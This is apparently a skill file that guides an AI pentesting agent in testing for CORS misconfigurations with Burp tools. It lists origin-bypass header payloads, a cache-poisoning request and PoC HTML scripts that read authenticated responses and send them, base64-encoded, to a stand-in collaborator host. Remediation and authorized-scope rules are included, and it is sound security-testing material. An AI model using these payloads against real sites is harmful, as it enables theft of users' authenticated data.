---
skill: cors-misconfiguration
name: Cross-Origin Resource Sharing (CORS) Misconfiguration Testing
version: 1.0.0
category: client-side
severity: high
owasp: [A05:2021, A01:2021]
cwe: [CWE-346, CWE-200, CWE-942]
tags: [vapt, cors, cross-origin, headers]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, origins_to_test]
outputs: [findings.json, poc/, evidence/]
---

# CORS Misconfiguration

## Purpose
Detect weak CORS configurations that allow arbitrary origins to read
authenticated responses — enabling cross-origin data theft of
authenticated user data.

## When to Use
- API endpoints with `Access-Control-Allow-Origin` (ACAO) header.
- Authenticated APIs accessed by SPAs.
- Endpoints with `Access-Control-Allow-Credentials: true`.
- Endpoints with wildcard or reflected origins.
- GraphQL / WebSocket endpoints with CORS.
- Any endpoint that returns `Access-Control-*` headers.

## Preconditions & Signals
- ACAO present in response.
- ACAO reflects the `Origin` header.
- `Access-Control-Allow-Credentials: true` combined with reflected or
  wildcard origin.
- `null` origin accepted.
- Prefix/suffix/wildcard matching bugs.
- Subdomain trust abused.

## Agent Workflow
1. **Identify CORS-enabled endpoints** — `get_proxy_history` and
   `get_sitemap` for responses with `Access-Control-Allow-Origin`.
2. **Baseline** — send request with no `Origin` header; note the response.
3. **Test standard Origin** — send `Origin: https://attacker.example`;
   observe ACAO reflection.
4. **Test malicious origins** — see payload library.
5. **Test with credentials** — send `Origin: https://attacker.example`
   + `Cookie: session=...`; observe whether:
   - ACAO reflects attacker origin
   - `Access-Control-Allow-Credentials: true`
   - Response contains sensitive data
6. **Test null origin** — `Origin: null`.
7. **Test subdomain trust** — `Origin: https://sub.target.example` and
   `Origin: https://attacker.target.example` (if you control a subdomain,
   or the client has a known subdomain takeover / open redirect).
8. **Test prefix/suffix bypass** — `Origin: https://target.example.evil.example`,
   `Origin: https://evil.target.example`.
9. **Test `Vary: Origin`** — if the response is cached, is the cache
   per-origin or shared? (cache poisoning)
10. **Confirm** — craft PoC HTML that fetches the endpoint from an
    attacker origin and reads the response.
11. **Evidence** — request with Origin, response headers, PoC HTML,
    leaked data.

## Payload Library

**Origin header values to test**
```
Origin: https://attacker.example
Origin: http://attacker.example
Origin: https://attacker.example:443
Origin: null
Origin: https://null
Origin: null.example
Origin: https://target.example
Origin: https://target.example.evil.example
Origin: https://evil.target.example
Origin: https://target.example%2eevil.example
Origin: https://target.example-evil.example
Origin: https://sub.target.example
Origin: https://attacker.target.example
Origin: https://target.example:80
Origin: https://TARGET.EXAMPLE
Origin: https://target.example.
Origin: https://target.example:443
Origin: https://attacker.example https://target.example
Origin: https://target.example@attacker.example
Origin: https://attacker.example@target.example
```

**Wildcard tests**
```
Origin: https://attacker.example
+ Access-Control-Allow-Origin: *
+ Access-Control-Allow-Credentials: true
(Per spec, * + credentials is not sent by browser — but some
implementations misbehave.)
```

**Reflected origin tests**
```
Origin: https://attacker.example
-> ACAO: https://attacker.example
-> Access-Control-Allow-Credentials: true
(Exploitable!)
```

**Null origin tests**
```
Origin: null
-> ACAO: null
-> Access-Control-Allow-Credentials: true
(Exploitable via sandboxed iframe!)
```

**Prefix/suffix matching tests**
```
Origin: https://target.example.evil.example
-> ACAO: https://target.example.evil.example  (suffix bug)

Origin: https://evil.target.example
-> ACAO: https://evil.target.example  (prefix bug)

Origin: https://target.example-evil.example
-> ACAO: https://target.example-evil.example  (hyphen bypass)
```

**Subdomain trust tests**
```
Origin: https://sub.target.example
(If you can host on a subdomain via subdomain takeover,
or if the subdomain has an open redirect — exploitable!)
```

**Preflight tests**
```http
OPTIONS /api/user HTTP/1.1
Origin: https://attacker.example
Access-Control-Request-Method: GET
Access-Control-Request-Headers: authorization
```
Observe:
- `Access-Control-Allow-Origin: https://attacker.example`
- `Access-Control-Allow-Credentials: true`
- `Access-Control-Allow-Methods: GET, POST, ...`
- `Access-Control-Allow-Headers: authorization`

**PoC HTML — reflected origin + credentials**
```html
<script>
fetch('https://target.example/api/me', {
  credentials: 'include'
})
.then(r => r.text())
.then(t => fetch('https://COLLAB/?c=' + btoa(t)));
</script>
```
Host this on `https://attacker.example`, victim visits, credentials are
sent (if `SameSite=None` and ACAO reflects attacker + credentials true),
response is exfiltrated.

**PoC HTML — null origin**
```html
<iframe sandbox="allow-scripts" srcdoc="
  <script>
    fetch('https://target.example/api/me', {credentials:'include'})
      .then(r=>r.text())
      .then(t=>fetch('https://COLLAB/?c='+btoa(t)));
  </script>
"></iframe>
```

**PoC HTML — subdomain + open redirect chain**
```html
<script>
fetch('https://sub.target.example/redirect?next=https://target.example/api/me', {
  credentials: 'include'
})
.then(r => r.text())
.then(t => fetch('https://COLLAB/?c=' + btoa(t)));
</script>
```

**Preflight bypass tests**
```
Send simple GET without preflight (no custom headers) — does browser
still enforce CORS? (Yes — but if server returns data with `*` ACAO
and no credentials, it's readable but not sensitive.)
```

**Cache poisoning via CORS**
```http
GET /api/me HTTP/1.1
Origin: https://attacker.example
(If cached, subsequent request without Origin might get the cached
ACAO: attacker.example response — check with second clean request.)
```

**CORS on WebSocket**
```
GET /ws HTTP/1.1
Upgrade: websocket
Origin: https://attacker.example
(WebSocket handshake — check if Origin is validated)
```

**CORS on GraphQL**
```http
POST /graphql HTTP/1.1
Origin: https://attacker.example
Content-Type: application/json
```
Check ACAO reflection.

## Detection & Validation
| Signal | Meaning |
|---|---|
| ACAO reflects arbitrary origin + credentials true | Exploitable |
| ACAO `*` + credentials false | Not exploitable (no credential leak) |
| ACAO `*` + credentials true | Misconfigured (browser blocks, but some clients may not) |
| `Origin: null` → ACAO: null + credentials true | Exploitable via sandbox |
| Suffix/prefix match bypass | Exploitable |
| Subdomain trust without subdomain control | Not exploitable |
| Subdomain trust + subdomain takeover | Exploitable |
| `Vary: Origin` missing | Cache poisoning risk |
| Preflight allows arbitrary headers | Wider attack surface |

## False Positives
- ACAO reflects origin but `Access-Control-Allow-Credentials: false`
  → browser won't send credentials, not exploitable for authenticated
  data (still leak of public data).
- Endpoint returns public data only.
- `SameSite=Lax`/`Strict` cookie blocks credential sending.
- Endpoint requires custom header that browsers preflight-reject.
- Origin whitelist enforced server-side properly.

## Burp MCP Hooks
- `get_proxy_history` to find all responses with `Access-Control-*`
  headers.
- `get_sitemap` for API endpoints.
- `send_http1_request` with custom `Origin` header for each test.
- `set_active_editor_contents` for crafting raw requests.
- Compare response headers across origin variations.

## Reporting
Endpoint, origin header tested, response headers, exploitability,
PoC HTML, data leaked, impact (authenticated data disclosure),
CVSS.

## Remediation
- Whitelist exact origins, not substrings or regex-based matching.
- Do not reflect `Origin` header.
- Do not use `*` with `Access-Control-Allow-Credentials: true`.
- Set `Vary: Origin` on CORS responses.
- Do not trust `null` origin (except for sandboxed iframes you control).
- Validate Origin against allowlist in preflight.
- Do not trust subdomains without ownership verification.
- Use `SameSite=Lax`/`Strict` cookies.
- Disable CORS on authenticated endpoints if not needed.

## Safety & Rules
- Authorized scope only.
- Use a test account for authenticated tests.
- Do not leak real user data — use canary tokens in collaborator.
- Do not host PoC on target domain.
- Clean up test artifacts.
- Log every request.

## References
- OWASP: "CORS"
- CWE-346 / CWE-200 / CWE-942
- PortSwigger: "CORS"
- PortSwigger: "Exploiting CORS misconfigurations"